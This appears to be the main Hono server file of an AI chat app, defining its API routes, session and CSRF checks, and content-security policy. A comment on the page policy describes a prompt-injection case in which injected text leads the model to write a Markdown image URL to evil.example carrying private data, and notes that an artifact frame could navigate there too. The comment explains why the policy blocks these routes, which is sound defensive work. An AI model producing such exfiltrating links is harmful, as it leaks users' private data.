import { join } from "node:path";
import { serveStatic } from "@hono/node-server/serve-static";
import { type Context, Hono, type MiddlewareHandler } from "hono";
import { bodyLimit } from "hono/body-limit";
import { compress } from "hono/compress";
import { csrf } from "hono/csrf";
import { createMiddleware } from "hono/factory";
import { etag } from "hono/etag";
import { timing } from "hono/timing";
import type { hc } from "hono/client";
import type { RequestIdVariables } from "hono/request-id";
import { HTTPException } from "hono/http-exception";
import { secureHeaders } from "hono/secure-headers";
import { createUIMessageStreamResponse, type UIMessage } from "ai";
import * as Effect from "effect/Effect";
import * as Option from "effect/Option";
import { z } from "zod";
import { ARTIFACT_CDNS } from "../shared/cdns.ts";
import { adminApi } from "./admin/routes.ts";
import { connectorsApi, oauthCallback } from "./mcp/routes.ts";
import * as McpServer from "./mcp-server/McpServer.ts";
import { guardOAuthConsent, oauthApi } from "./oauth/routes.ts";
import type { SignedInEnv } from "./auth.ts";
import * as Auth from "./auth/Auth.ts";
import * as SignInProviders from "./auth/SignInProviders.ts";
import * as Branding from "./branding/Branding.ts";
import * as PonderConfig from "./config.ts";
import { embedOriginOf, isSameHost } from "./config.ts";
import { embedApp } from "./embed/app.ts";
import { bootPage, meOf, skillOptions } from "./boot-page.ts";
import { Accounts } from "./people/Accounts.ts";
import { areas } from "./people/onboarding.ts";
import { Teams } from "./teams/Teams.ts";
import * as Credits from "./credits/Credits.ts";
import { creditUsage } from "./credits/CreditUsage.ts";
import { MAX_RECORDING_BYTES, transcribe } from "./dictation/transcribe.ts";
import * as Files from "./files.ts";
import { admitChat, internalRoutes } from "./internal-routes.ts";
import { fileHeaders, refusalText } from "./files.ts";
import * as Memory from "./memory.ts";
import { memoryApi } from "./memory/routes.ts";
import { schedulesApi } from "./schedules/routes.ts";
import * as Models from "./models/Models.ts";
import type { LimitName } from "./limits/RateLimits.ts";
import { limitPerPerson } from "./rate-limit.ts";
import * as Sandbox from "./python/pyodide.ts";
import * as Settings from "./settings/Settings.ts";
import { searchThreads } from "./thread-search.ts";
import * as Database from "./runtime/Database.ts";
import { route } from "./runtime/route.ts";
import { runtime } from "./runtime/runtime.ts";
import { threadResponse } from "./thread-cache.ts";
import * as ReplySuggestions from "./reply-suggestions.ts";
import * as ReplyFeedback from "./threads/ReplyFeedback.ts";
import * as Threads from "./threads/Threads.ts";
import * as Runs from "./telemetry/Runs.ts";
import { uploadLimit } from "./upload-limit.ts";
import { validate } from "./validate.ts";
import { WEB_BUILD } from "./web-build.ts";
import * as Replies from "./workflow/replies.ts";
import { teamsApi } from "./teams/routes.ts";
import { peopleApi, workspacesApi } from "./workspaces/routes.ts";

/**
 * The HTTP API, served by Nitro (nitro.config.ts), which also compiles the chat workflow
 * ("use workflow", "use step") and serves the workflow's internal flow route. Start-up
 * work (migrations, the Postgres World's worker) is in server/plugins/startup.ts.
 */
type Env = { Variables: SignedInEnv["Variables"] & RequestIdVariables & { frameSrc: string } };
const app = new Hono<Env>();

// Immutable process config values cached per Effect runtime so hot middleware avoids
// allocating an Effect fiber on every request while tests that swap runtimes stay isolated.
const embedHostCache = new WeakMap<object, string | undefined>();
const trustedOriginsCache = new WeakMap<object, string[]>();

// The embed host (PONDER_EMBED_HOST) serves Dashboards' frames and nothing else (embed/app.ts): first of
// all, so none of the app's routes, headers or pages answers on it. On every other host, the page policy
// below lets frames load from it.
const embedHostFirst: MiddlewareHandler<Env> = async (c, next) => {
	const current = runtime();
	let embedHost: string | undefined;
	if (embedHostCache.has(current)) {
		embedHost = embedHostCache.get(current);
	} else {
		embedHost = await route(
			c,
			PonderConfig.PonderConfig.useSync((config) => Option.getOrUndefined(config.embedHost)),
		);
		embedHostCache.set(current, embedHost);
	}
	if (embedHost && isSameHost(new URL(c.req.url).host, embedHost)) return embedApp.fetch(c.req.raw);
	c.set("frameSrc", embedHost ? embedOriginOf(embedHost) : "'none'");
	await next();
};
app.use("*", embedHostFirst);

// Only our own ID, never the visitor's X-Request-Id, so an ID in a bug report names one request
// we served. Cloudflare's cf-ray finds it in Cloudflare's logs too; without Cloudflare in front,
// anyone can send that header, so it must look like one.
app.use("*", async (c, next) => {
	const ray = c.req.header("cf-ray");
	c.set("requestId", ray && /^[\w-]{1,64}$/.test(ray) ? ray : crypto.randomUUID());
	await next();
	c.res.headers.set("X-Request-Id", c.var.requestId);
});

/**
 * What the app's pages may load. A reply is Markdown, and a Markdown image loads by
 * itself as soon as the reply shows: text that a page or an email put in front of the
 * model could make it write ![](https://evil.example/?d=<something private>), and the
 * browser would send the data out with nobody clicking. So images and media load only
 * from this server, data and blob URLs, and the CDNs an HTML artifact may use (its frame
 * is held to this policy too). Scripts, styles and fetch are left as they are.
 *
 * No frame may load an address but the embed host's. An HTML artifact runs script in its
 * frame, and could send the frame itself to https://evil.example/?d=<something private>.
 * Its own policy (web/artifacts/html.ts) cannot stop that, but this one can: a browser
 * checks where a frame goes against the page that holds it. Every other frame in the app
 * is a srcdoc frame, which loads no address, so they all still show. A Dashboard's frame
 * loads from PONDER_EMBED_HOST, which serves only Dashboards (embed/app.ts); without it,
 * `frameSrc` is 'none'.
 */
const pagePolicy = (frameSrc: string) =>
	[
		`img-src 'self' data: blob: ${ARTIFACT_CDNS.join(" ")}`,
		"media-src 'self' data: blob:",
		"object-src 'none'",
		`frame-src ${frameSrc}`,
		"frame-ancestors 'none'",
		"form-action 'self'",
		"base-uri 'self'",
	].join("; ");

// Cloudflare sends HSTS and Referrer-Policy. An HTML artifact's frame has no origin of its own (web/artifacts/html.ts), so a same-origin CORP would block what it loads from here.
// A same-origin COOP would cut the connector sign-in popup off once it reaches the provider (web/connectors/sign-in.ts).
app.use(
	"*",
	secureHeaders({
		xFrameOptions: "DENY",
		crossOriginOpenerPolicy: "same-origin-allow-popups",
		strictTransportSecurity: false,
		referrerPolicy: false,
		crossOriginResourcePolicy: false,
	}),
);

// The API's files set their own policy (/api/files/:id), and JSON/MCP/discovery routes need none.
app.use("*", async (c, next) => {
	await next();
	if (!c.req.path.startsWith("/api/") && c.req.path !== "/mcp" && !c.req.path.startsWith("/.well-known/") && !c.res.headers.has("Content-Security-Policy"))
		c.res.headers.set("Content-Security-Policy", pagePolicy(c.get("frameSrc") ?? "'none'"));
});

// For the uptime checks: the server answers and its database does, within 3 seconds. 503 otherwise.
// The reference for a thin route (docs/effect.md): one effect, its failures mapped to answers.
const databaseUnavailable = (_: unknown, c: Context) => c.text("database unavailable", 503);
app.get("/health", (c) =>
	route(c, Database.pingWithin("3 seconds").pipe(Effect.map(() => c.text("ok"))), {
		SqlError: databaseUnavailable,
		TimeoutError: databaseUnavailable,
	}),
);

// ponder-ops's control on 127.0.0.1: /_internal/status, /_internal/drain and /health/deep (internal-routes.ts).
// Outside /api: they take the ops secret, not a session. Caddy keeps them from the internet.
app.route("/", internalRoutes);

// The end of a connector's OAuth sign-in (mcp/routes.ts). It reads the session itself.
app.get("/oauth/mcp/callback", oauthCallback);

// OAuth 2.1 / OIDC / RFC 9728 Protected Resource Metadata discovery for external MCP clients.
const oauthDiscovery = (c: Context) =>
	route(
		c,
		Auth.Auth.use((auth) => auth.oauthMetadata(c.req.raw)),
	);
app.on(["GET", "HEAD"], "/.well-known/oauth-protected-resource", oauthDiscovery);
app.on(["GET", "HEAD"], "/.well-known/oauth-protected-resource/mcp", oauthDiscovery);
app.on(["GET", "HEAD"], "/.well-known/oauth-authorization-server", oauthDiscovery);
app.on(["GET", "HEAD"], "/.well-known/oauth-authorization-server/api/auth", oauthDiscovery);
app.on(["GET", "HEAD"], "/.well-known/openid-configuration", oauthDiscovery);

// Stateless Streamable HTTP MCP server (server/mcp-server/McpServer.ts). Authenticates via OAuth 2.1 Bearer/DPoP tokens.
const mcpServerHandler = (c: Context) =>
	route(
		c,
		McpServer.McpServer.use((mcp) => mcp.handle(c.req.raw)),
	);
app.all("/mcp", mcpServerHandler);

// The organisation's branding (branding/Branding.ts). Before the session check: the sign-in page shows it.
// Which logos an admin set, and the configured app name (default "Ponder Chat"). Both are cached in memory.
app.get("/api/brand", (c) =>
	route(
		c,
		Effect.map(
			Branding.Branding.use((branding) => Effect.all({ logos: branding.versions, appName: branding.appName }, { concurrency: "unbounded" })),
			(brand) => c.json(brand),
		),
	),
);

// A logo's image. Its address carries its version (?v=), so a browser keeps it for good; a new logo has a new address.
app.get("/api/brand/logo/:theme", async (c) => {
	const theme = c.req.param("theme");
	if (!Branding.isTheme(theme)) return c.json({ error: "Not found" }, 404);
	return route(
		c,
		Effect.map(
			Branding.Branding.use((branding) => branding.logo(theme)),
			Option.match({
				onNone: () => c.json({ error: "Not found" }, 404),
				onSome: (logo) =>
					c.body(new Uint8Array(logo.data), 200, {
						"Content-Type": logo.mediaType,
						"Cache-Control": c.req.query("v") === String(logo.version) ? "public, max-age=31536000, immutable" : "no-cache",
						"X-Content-Type-Options": "nosniff",
						// An SVG opened on its own is a page: no script, no loads, styles inside it only.
						"Content-Security-Policy": "default-src 'none'; style-src 'unsafe-inline'; sandbox",
					}),
			}),
		),
	);
});

// Which ways to sign in the sign-in page offers: Microsoft, when an admin set it up (auth/microsoft.ts), and email unless it is off.
// Before the session check: the page asks before anyone is signed in. The chat page has it in its boot data.
app.get("/api/sign-in", (c) =>
	route(
		c,
		Effect.map(
			SignInProviders.SignInProviders.use((providers) => providers.active),
			(active) => c.json({ microsoft: Option.isSome(active.microsoft), email: active.email }),
		),
	),
);

// Server-Timing, for the network panel to tell server time from network time. Before the session check, so the
// total counts it. Not on the chat's streams: the header leaves before the reply ends. The chat page streams too,
// so its total ends when the page's head goes out, before its boot data is read (boot-page.ts).
app.use("/", timing());
app.use("/api/threads", timing());
app.use("/api/threads/:id", timing());

// Sign-in and OAuth 2.1 provider endpoints (auth/Auth.ts). Every other /api route needs a signed-in person.
app.post("/api/auth/oauth2/consent", guardOAuthConsent);
app.on(["GET", "POST"], "/api/auth/*", (c) =>
	route(
		c,
		Auth.Auth.use((auth) => auth.handler(c.req.raw)),
	),
);
// The session cookie is SameSite=Lax, which a sibling subdomain still counts as same-site, so a change comes only from Ponder's own pages.
app.use(
	"/api/*",
	csrf({
		origin: (origin, c) => {
			const current = runtime();
			const cached = trustedOriginsCache.get(current);
			if (cached) return cached.includes(origin);
			return route(
				c,
				PonderConfig.PonderConfig.useSync((config) => Auth.trustedOrigins(config.hosts)),
			).then((origins) => {
				trustedOriginsCache.set(current, origins);
				return origins.includes(origin);
			});
		},
		secFetchSite: "same-origin",
	}),
	createMiddleware<Env>(async (c, next) => {
		const site = c.req.header("sec-fetch-site");
		if (!["GET", "HEAD", "OPTIONS"].includes(c.req.method) && (site === "cross-site" || site === "same-site")) return c.text("Forbidden", 403);
		await next();
	}),
);
// createMiddleware: an inline handler here would type its input as `any`.
app.use(
	"/api/*",
	createMiddleware<Env>(async (c, next) => {
		const session = await route(
			c,
			Auth.Auth.use((auth) => auth.session(c.req.raw.headers)),
		);
		if (Option.isNone(session)) return c.json({ error: "Sign in first." }, 401);
		c.set("user", session.value.user);
		c.set("sessionId", session.value.session.id);
		await next();
	}),
);
const userOf = (c: Context<Env>) => c.get("user").id;
/** At most so many uses per person (rate-limit.ts). */
const perPerson = (limit: LimitName, options?: { plain?: boolean }) => limitPerPerson(limit, (c: Context<Env>) => userOf(c), options);

// A repeated or odd query value is ignored, not refused.
const threadListQuery = z.object({ workspace: z.string().max(100).optional() });
const searchQuery = z.object({
	q: z
		.string()
		.default("")
		.catch("")
		.transform((q) => q.slice(0, 200)),
});
const threadTitle = z.object({
	title: z
		.string()
		.optional()
		.transform((title) => (title ?? "").slice(0, 120)),
});
// The messages are the AI SDK's UIMessages, which the workflow reads; only the shape is checked here.
// workspaceId is read on a new chat's first message only (workflow/replies.ts). dashboardContext: the Dashboard the
// person writes from, which the server reads itself (workspaces/dashboards/Dashboards.ts contextFor); only for this turn.
const chatBody = z.object({
	id: z.string(),
	messages: z.array(z.custom<UIMessage>()).min(1),
	model: z.string().optional(),
	workspaceId: z.string().max(200).optional(),
	dashboardContext: z.object({ dashboardId: z.string().min(1).max(120), currentPath: z.string().max(500).optional() }).optional(),
});
const streamQuery = z.object({ startIndex: z.coerce.number().int().min(0).max(Number.MAX_SAFE_INTEGER).default(0).catch(0) });
const memoryQuery = z.object({ wait: z.string().optional().catch(undefined) });
const usageQuery = z.object({ thread: z.string().optional().catch(undefined) });
const feedbackBody = z.object({ rating: z.enum(ReplyFeedback.RATINGS) });

/**
 * A message and the thread it goes in, as the page sends them: the longest thread in use
 * is about 1 MB as JSON. Files go in as links to uploads, not in the body.
 */
const chatLimit = bodyLimit({
	maxSize: 8 * 1024 * 1024,
	onError: (c) => c.text("This chat is too long to send. Start a new chat.", 413),
});

const recordingLimit = bodyLimit({
	maxSize: MAX_RECORDING_BYTES,
	onError: (c) => c.json({ error: "That recording is too long. Record it in shorter parts." }, 413),
});

/**
 * The API that the web app calls. The routes are chained so that Hono can infer their
 * paths, inputs and answers: AppType below, for the typed client in web/api.ts.
 */
const api = app
	// Who is signed in, their role (read from the database, not the cookie), and their credits for today.
	.get("/api/me", (c) =>
		route(
			c,
			Effect.map(meOf(c.get("user")), (me) => c.json(me)),
		),
	)

	.put("/api/me/onboarding", validate("json", z.object({ area: z.enum(areas) })), async (c) => {
		const { area } = c.req.valid("json");
		const id = userOf(c);
		if (area !== "chat") {
			const scope = await route(
				c,
				Teams.use((teams) => teams.adminScope(id)),
			);
			if (Option.getOrNull(scope) !== area) return c.json({ error: "You don’t have access to this guide." }, 403);
		}
		await route(
			c,
			Accounts.use((accounts) => accounts.onboarding.dismiss(id, area)),
		);
		return c.json({ ok: true });
	})

	// The admin pages' API (admin/routes.ts). Every route there needs the admin role.
	.route("/api/admin", adminApi)

	// OAuth 2.1 consent inspection and connected-app revocation (oauth/routes.ts).
	.route("/api/oauth", oauthApi)

	// Connectors: the MCP servers each person connected (server/mcp/).
	.route("/api/connectors", connectorsApi)

	// Workspaces and the people picker (server/workspaces/). A workspace the person can't use is a 404.
	.route("/api/workspaces", workspacesApi)
	.route("/api/people", peopleApi)
	// Teams for the share picker (server/teams/): any signed-in person, names and member counts only.
	.route("/api/teams", teamsApi)

	// Whether the chat can run Python, for the attach button.
	.get("/api/features", (c) =>
		route(
			c,
			Effect.map(Effect.all({ python: Sandbox.Sandbox.use((sandbox) => sandbox.ready), settings: Settings.Settings.use((settings) => settings.get) }), ({ python, settings }) =>
				c.json({ python, maxFileMb: settings.maxFileMb, maxDocumentMb: settings.maxDocumentMb }),
			),
		),
	)

	// The models a person can pick (only those with Zero Data Retention), and the one picked when they have not chosen.
	.get("/api/models", (c) =>
		route(
			c,
			Effect.map(
				Models.Models.use((models) => models.available),
				(available) => c.json(available),
			),
		),
	)

	// The skills that are on, for the $ menu: names and descriptions, not the instructions.
	.get("/api/skills", (c) =>
		route(
			c,
			Effect.map(skillOptions, (skills) => c.json({ skills })),
		),
	)

	.get("/api/credits", (c) =>
		route(
			c,
			Effect.map(
				Credits.Credits.use((credits) => credits.status(userOf(c))),
				(status) => c.json(status),
			),
		),
	)

	// Settings, Usage: the signed-in person's own credits per day and what used them (credits/CreditUsage.ts).
	.get("/api/credits/usage", (c) =>
		route(
			c,
			Effect.map(creditUsage(userOf(c)), (usage) => c.json(usage)),
		),
	)

	// Out of credits: ask the admins for more (credits/ExtraCredits.ts). One request waits at a time.
	.post("/api/credits/request", perPerson("creditRequest"), (c) =>
		route(
			c,
			Effect.flatMap(Auth.appOrigin(c.req.raw.headers), (origin) =>
				Effect.map(
					Credits.Credits.use((credits) => credits.request(c.get("user"), origin)),
					(status) => c.json(status),
				),
			),
			{
				AlreadyAsked: (error, c) => c.json({ error: error.message }, 409),
				CreditsLeft: (error, c) => c.json({ error: error.message }, 400),
			},
		),
	)

	// The list revalidates by its content and goes gzipped; one thread has its own cache (thread-cache.ts).
	// `?workspace=<id>`: only the person's chats in that workspace (the workspace page's "Your chats").
	.get("/api/threads", compress(), etag(), validate("query", threadListQuery), (c) =>
		route(
			c,
			Effect.map(
				Threads.Threads.use((threads) => threads.list(userOf(c), c.req.valid("query").workspace)),
				(threads) => c.json({ threads }),
			),
		),
	)

	// Search in the person's chats (thread-search.ts). Before /api/threads/:id, which would take "search" as an id.
	.get("/api/threads/search", perPerson("search"), validate("query", searchQuery), (c) =>
		route(
			c,
			Effect.map(searchThreads(userOf(c), c.req.valid("query").q), (threads) => c.json({ threads })),
		),
	)

	.patch("/api/threads/:id", validate("json", threadTitle), (c) =>
		route(
			c,
			Effect.map(
				Threads.Threads.use((threads) => threads.rename(c.req.param("id"), userOf(c), c.req.valid("json").title)),
				(renamed) => (renamed ? c.json({ ok: true }) : c.json({ error: "Not found" }, 404)),
			),
		),
	)

	// To the trash, where it stays for 30 days (threads/Threads.ts). A reply still running stops first (workflow/replies.ts).
	.delete("/api/threads/:id", (c) =>
		route(
			c,
			Effect.map(
				Replies.Replies.use((replies) => replies.trash(c.req.param("id"), userOf(c))),
				(trashed) => (trashed ? c.json({ ok: true }) : c.json({ error: "Not found" }, 404)),
			),
		),
	)

	.post("/api/threads/:id/restore", (c) =>
		route(
			c,
			Effect.map(
				Threads.Threads.use((threads) => threads.restore(c.req.param("id"), userOf(c))),
				(restored) => (restored ? c.json({ ok: true }) : c.json({ error: "Not found" }, 404)),
			),
		),
	)

	// The person's trash (Settings → Trash), and deleting from it for good.
	.get("/api/trash", (c) =>
		route(
			c,
			Effect.map(
				Threads.Threads.use((threads) => threads.trashed(userOf(c))),
				(threads) => c.json({ threads }),
			),
		),
	)

	.delete("/api/trash", (c) =>
		route(
			c,
			Effect.map(
				Replies.Replies.use((replies) => replies.emptyTrash(userOf(c))),
				(deleted) => c.json({ deleted }),
			),
		),
	)

	.delete("/api/trash/:id", (c) =>
		route(
			c,
			Effect.map(
				Replies.Replies.use((replies) => replies.remove(c.req.param("id"), userOf(c))),
				(deleted) => (deleted ? c.json({ ok: true }) : c.json({ error: "Not found" }, 404)),
			),
		),
	)

	.get("/api/threads/:id", (c) => route(c, threadResponse(c, c.req.param("id"), userOf(c))))

	// Opened: a schedule's chat is no longer unread. A POST, as GET /api/threads/:id may answer 304 from its cache.
	.post("/api/threads/:id/read", (c) =>
		route(
			c,
			Effect.map(
				Threads.Threads.use((threads) => threads.markRead(c.req.param("id"), userOf(c))),
				(marked) => (marked ? c.json({ ok: true }) : c.json({ error: "Not found" }, 404)),
			),
		),
	)

	// Thumbs up / down on a chat's replies (threads/ReplyFeedback.ts). Separate from /api/threads/:id
	// so voting never changes the saved thread or invalidates its cache on the person's device.
	.get("/api/threads/:id/feedback", (c) =>
		route(
			c,
			Effect.map(
				ReplyFeedback.ReplyFeedback.use((feedback) => feedback.forThread(c.req.param("id"), userOf(c))),
				(feedback) => c.json({ feedback }, 200, { "Cache-Control": "no-store" }),
			),
		),
	)

	.put("/api/threads/:id/feedback/:messageId", validate("json", feedbackBody), (c) => {
		const threadId = c.req.param("id");
		const messageId = c.req.param("messageId");
		const owner = userOf(c);
		const { rating } = c.req.valid("json");
		return route(
			c,
			Effect.gen(function* () {
				const feedback = yield* ReplyFeedback.ReplyFeedback;
				let saved = yield* feedback.vote(threadId, messageId, owner, rating);
				// A vote right as the stream ends can arrive a moment before the run's last step saves the reply.
				if (!saved) {
					const threadOwner = yield* Threads.Threads.use((threads) => threads.owner(threadId));
					if (Option.isSome(threadOwner) && threadOwner.value === owner) {
						yield* Replies.Replies.use((replies) => replies.whenFinished(threadId));
						saved = yield* feedback.vote(threadId, messageId, owner, rating);
					}
				}
				return saved ? c.json({ rating }) : c.json({ error: "Not found" }, 404);
			}),
		);
	})

	.delete("/api/threads/:id/feedback/:messageId", (c) =>
		route(
			c,
			Effect.map(
				ReplyFeedback.ReplyFeedback.use((feedback) => feedback.clear(c.req.param("id"), c.req.param("messageId"), userOf(c))),
				(cleared) => (cleared ? c.json({ ok: true }) : c.json({ error: "Not found" }, 404)),
			),
		),
	)

	// What to ask next, under a chat's newest reply (reply-suggestions.ts). The page asks for them (POST) once it
	// has watched a reply finish, which is a moment before the run's last step saves it. The POST answers a line of
	// JSON each time the model finishes one, then the whole list, so the page shows each as it comes.
	.get("/api/threads/:id/suggestions", (c) =>
		route(
			c,
			Effect.map(
				ReplySuggestions.ReplySuggestions.use((suggestions) => suggestions.latest(c.req.param("id"), userOf(c))),
				(found) =>
					c.json(
						Option.getOrElse(found, (): ReplySuggestions.Suggestions => ({ messageId: "", suggestions: [] })),
						200,
						{ "Cache-Control": "no-store" },
					),
			),
		),
	)

	.post("/api/threads/:id/suggestions", (c) => {
		const threadId = c.req.param("id");
		const owner = userOf(c);
		const encoder = new TextEncoder();
		let closed = false;
		const body = new ReadableStream<Uint8Array>({
			start(controller) {
				const send = (found: ReplySuggestions.Suggestions) => {
					if (!closed) controller.enqueue(encoder.encode(`${JSON.stringify(found)}\n`));
				};
				void route(
					c,
					Effect.gen(function* () {
						const threadOwner = yield* Threads.Threads.use((threads) => threads.owner(threadId));
						if (Option.isSome(threadOwner) && threadOwner.value === owner) yield* Replies.Replies.use((replies) => replies.whenFinished(threadId));
						const found = yield* ReplySuggestions.ReplySuggestions.use((suggestions) => suggestions.suggest(threadId, owner, send));
						send(Option.getOrElse(found, (): ReplySuggestions.Suggestions => ({ messageId: "", suggestions: [] })));
					}).pipe(Effect.tapCause((cause) => Effect.logError("reply suggestions:", cause))),
				)
					.catch(() => undefined)
					.finally(() => {
						if (!closed) controller.close();
						closed = true;
					});
			},
			cancel() {
				closed = true;
			},
		});
		return c.body(body, 200, { "Content-Type": "application/x-ndjson", "Cache-Control": "no-store" });
	})

	// A run with no messages fails before it writes, and its stream would never close, so chatBody refuses it.
	// The chat transport shows the response text as the error, so its errors are plain text.
	// The chat routes answer a stream, so their type is Response, as it always was: the chat transport reads them.
	// While ponder-ops drains the server for an update, a new message is refused (internal-routes.ts); streams go on.
	// admitChat is first, so a message admitted before the drain counts as a run until its start ends.
	.post("/api/chat", admitChat, perPerson("chat", { plain: true }), chatLimit, validate("json", chatBody, { error: "Nothing to send.", plain: true }), (c): Promise<Response> => {
		const body = c.req.valid("json");
		return route(
			c,
			Effect.map(
				Replies.Replies.use((replies) =>
					replies.start({
						threadId: body.id,
						owner: userOf(c),
						messages: body.messages,
						model: body.model,
						workspaceId: body.workspaceId,
						...(body.dashboardContext && { dashboardContext: body.dashboardContext }),
					}),
				),
				(reply) => createUIMessageStreamResponse({ stream: reply.stream, headers: { "x-workflow-run-id": reply.runId } }),
			),
			{
				MessageRefused: (error, c) => c.text(error.message, 400),
				OutOfCredits: (error, c) => c.text(error.message, 402),
				TooManyReplies: (error, c) => c.text(error.message, 429),
				ThreadNotYours: (_, c) => c.json({ error: "Not found" }, 404),
				WorkspaceNotFound: (error, c) => c.text(error.message, 404),
				// The chat is the person's own, so it may say why: they were removed from its workspace.
				WorkspaceAccessLost: (error, c) => c.text(error.message, 403),
			},
		);
	})

	// A reply, from its start or from `startIndex` (the UI chunks the page already has).
	// :id is the thread (a reloaded page) or the run (WorkflowChatTransport after a dropped
	// connection). 204 when the thread has no run.
	.get("/api/chat/:id/stream", validate("query", streamQuery), (c): Promise<Response> =>
		route(
			c,
			Effect.map(
				Replies.Replies.use((replies) => replies.follow(c.req.param("id"), userOf(c), c.req.valid("query").startIndex)),
				Option.match({
					onNone: () => c.body(null, 204),
					onSome: (reply) => createUIMessageStreamResponse({ stream: reply.stream, headers: { "x-workflow-run-id": reply.runId } }),
				}),
			),
		),
	)

	// Stop: closing the request does not end a run; this does.
	.post("/api/chat/:id/stop", (c) =>
		route(
			c,
			Effect.map(
				Replies.Replies.use((replies) => replies.stop(c.req.param("id"), userOf(c))),
				(stopped) => c.json({ stopped }),
			),
		),
	)

	// Schedules (server/schedules/): the person's own prompts that run at a time or on a cadence.
	.route("/api/schedules", schedulesApi)

	// Memory (server/memory/routes.ts): what Ponder remembers about the person, and the decisions behind it.
	.route("/api/memory", memoryApi)

	// A chat's memory decisions. With ?wait=1, first waits for the reply to be saved and its memory save to end.
	.get("/api/threads/:id/memory", validate("query", memoryQuery), (c) => {
		const threadId = c.req.param("id");
		const wait = Boolean(c.req.valid("query").wait);
		const saved = wait ? Replies.Replies.use((replies) => replies.whenFinished(threadId)) : Effect.void;
		return route(
			c,
			saved.pipe(
				Effect.andThen(Memory.Memory.use((memory) => memory.threadSaves(userOf(c), threadId, { settle: wait }))),
				Effect.map((saves) => c.json({ saves })),
			),
		);
	})

	// The upload is a form, read by the route: a form validator would read the body
	// itself and turn "too large" (uploadLimit) into a 400.
	.post("/api/files", perPerson("upload"), uploadLimit, async (c) => {
		const form = await c.req.formData();
		const file = form.get("file");
		if (!(file instanceof File)) return c.json({ error: "No file in the upload." }, 400);
		return route(
			c,
			Effect.map(
				Files.Files.use((files) => files.save(userOf(c), file)),
				(stored) => c.json(stored),
			),
			{ FileRefused: (refused, c) => c.json({ error: refusalText(file.name, refused) }, 400) },
		);
	})

	.get("/api/files/:id", (c) =>
		route(
			c,
			Effect.map(
				Files.Files.use((files) => files.load(c.req.param("id"), userOf(c))),
				Option.match({
					onNone: () => c.json({ error: "Not found" }, 404),
					onSome: (file) => c.body(new Uint8Array(file.data), 200, { ...fileHeaders(file.name, file.media_type), "Cache-Control": "private, max-age=31536000, immutable" }),
				}),
			),
		),
	)

	// Dictation (dictation/transcribe.ts): the body is the recording itself, and the answer is its text.
	.post("/api/dictation", perPerson("dictation"), recordingLimit, async (c) => {
		const audio = new Uint8Array(await c.req.arrayBuffer());
		return route(
			c,
			Effect.map(transcribe(c.get("user"), audio), (text) => c.json({ text })),
			{
				RecordingRefused: (error, c) => c.json({ error: error.message }, 400),
				OutOfCredits: (error, c) => c.json({ error: error.message }, 402),
				DictationFailed: (error, c) => c.json({ error: error.message }, 502),
				NoOpenRouterKey: (error, c) => c.json({ error: error.message }, 503),
			},
		);
	})

	// Tokens and cost of a person's runs, optionally for one thread.
	.get("/api/usage", validate("query", usageQuery), (c) =>
		route(
			c,
			Effect.map(
				Runs.Runs.use((runs) => runs.usageReport({ user: userOf(c), thread: c.req.valid("query").thread })),
				(report) => c.json(report),
			),
		),
	);

/** The API's routes, for the typed client (web/api.ts). Import it as a type only, so no server code reaches the browser. */
export type AppType = typeof api;
/** The typed client itself. web/api.ts declares its client with it: the real one loads at the first request. */
export type ApiClient = ReturnType<typeof hc<AppType>>;

// The admin pages are their own app (web/admin.html) with its own routes under /admin/.
const adminPage = serveStatic({ path: join(WEB_BUILD, "admin.html"), precompressed: true });
app.get("/admin", adminPage);
app.get("/admin/*", adminPage);

// The chat page and OAuth consent page, with the data their first screen needs (boot-page.ts).
app.get("/", bootPage);
app.get("/consent", bootPage);

// Vite names each file in assets/ by its content, so a browser may keep it for good: a new
// build has new names. Without this, Cloudflare told browsers to keep them 4 hours, after
// which each visit asked again for every file.
app.use("/assets/*", async (c, next) => {
	await next();
	if (c.res.status === 200) c.res.headers.set("Cache-Control", "public, max-age=31536000, immutable");
});
// The build keeps brotli and gzip copies of its text files, at the highest levels (scripts/compress-web.ts).
app.use("/*", serveStatic({ root: WEB_BUILD, precompressed: true }));

// An unknown API address answers in the API's shape. Any other is Hono's own 404, as before.
app.notFound((c) => (c.req.path.startsWith("/api/") ? c.json({ error: "Not found" }, 404) : c.text("404 Not Found", 404)));

// The sub-apps (admin, connectors, memory) have no handler of their own, so their errors end here too.
app.onError((error, c) => {
	// A refusal that a route or middleware threw carries its own answer. A 5xx one is a fault,
	// such as an answer that does not fit its schema (defineHandler in hono/handler): logged and
	// answered as any other.
	if (error instanceof HTTPException && error.status < 500) return error.getResponse();
	// The console, as Effect's logger writes it: Hono calls this without waiting, and the
	// error may be the runtime's own, such as one that could not be built.
	const id = c.var.requestId;
	console.error(`request failed: ${c.req.method} ${c.req.path} [${id}]:`, error);
	const message = "Something went wrong. Try again.";
	if (isChat(c.req.path)) return c.text(`${message} (${id})`, 500);
	return c.req.path.startsWith("/api/") ? c.json({ error: message, requestId: id }, 500) : c.text("Internal Server Error", 500);
});

export default app;

/** The chat routes answer in plain text: the chat transport shows the response text as the error. */
function isChat(path: string) {
	return path === "/api/chat" || path.startsWith("/api/chat/");
}
